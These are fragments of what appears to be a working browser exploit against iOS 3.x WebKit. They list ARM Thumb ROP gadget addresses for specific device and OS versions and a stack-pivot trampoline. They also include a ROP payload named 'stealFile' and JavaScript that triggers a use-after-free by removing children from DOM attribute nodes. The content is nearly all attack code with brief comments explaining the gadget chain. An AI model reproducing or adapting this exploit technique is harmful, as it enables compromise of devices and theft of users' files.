```
// 33b4dc92        4698        mov         sp, r3
// 33b4dc94        bfic        pop       {r2, r3, r4}
// 33b4dc96        4690        mov         r8, r2
// 33b4dc98        469a        mov         sl, r3
// 33b4dc9a        46a3        mov         fp, r4
// 33b4dc9c        bdf0        pop       {r4, r5, r6, r7, pc}
```

```
// note that we need to use jmpaddr+1 to enter thumb mode
// [for iOS 3.0 (2G/3G) use gadget at 0x31d8efb4]
//
//
// iOS 3.1.3 GS3:
```

so we do it in two stages:

```
// 3299d162        6a07        ldr         r7, [r0, #32]
// 3299d164        f8d00d28    ldr.w       sp, [r0, #40]
// 3299d168        6a40        ldr         r0, [r0, #36]
// 3299d16a        4700        bx          r0
//
// r0 is a pointer to the crafted node. We point r7 to our crafted stack,
// and r0 to 0x328c23ee.
```

the stack pointer points to something we don't control as the node is
40 bytes long.

```
// 328c23ee        fla7d000    sub.w       sp, r7, #0      ; 0x0
// 328c23f2        bd80        pop         {r7, pc}
//
```

```
//iOS3
var trampoline = "*123456789012" + encode_uint32(0x3298d163);
//var ropshellcode = vibrate_rop_3_1_3gs();
//we have to skip the first 28 bytes
var ropshellcode = stealFile_rop_3_1_3gs(0x600001c);
```

```
//30
var trampoline = "*123456789012" + encode_uint32(0x33b4dc93);
//var ropshellcode = vibrate_rop_3_1_3g();
```

```
for(var i = 0; i < attrs.length; i++) {
    attrs[i] = document.createAttribute("PWN");
    attrs[i].nodeValue = 0;
}
```

```
// dangling pointers are us.
for(var i = 0; i < attrs.length; i++) {
    // bug trigger (used repeatedly to increase reliability)
    attrs[i].removeChild(attrs[i].childNodes[0]);
}
```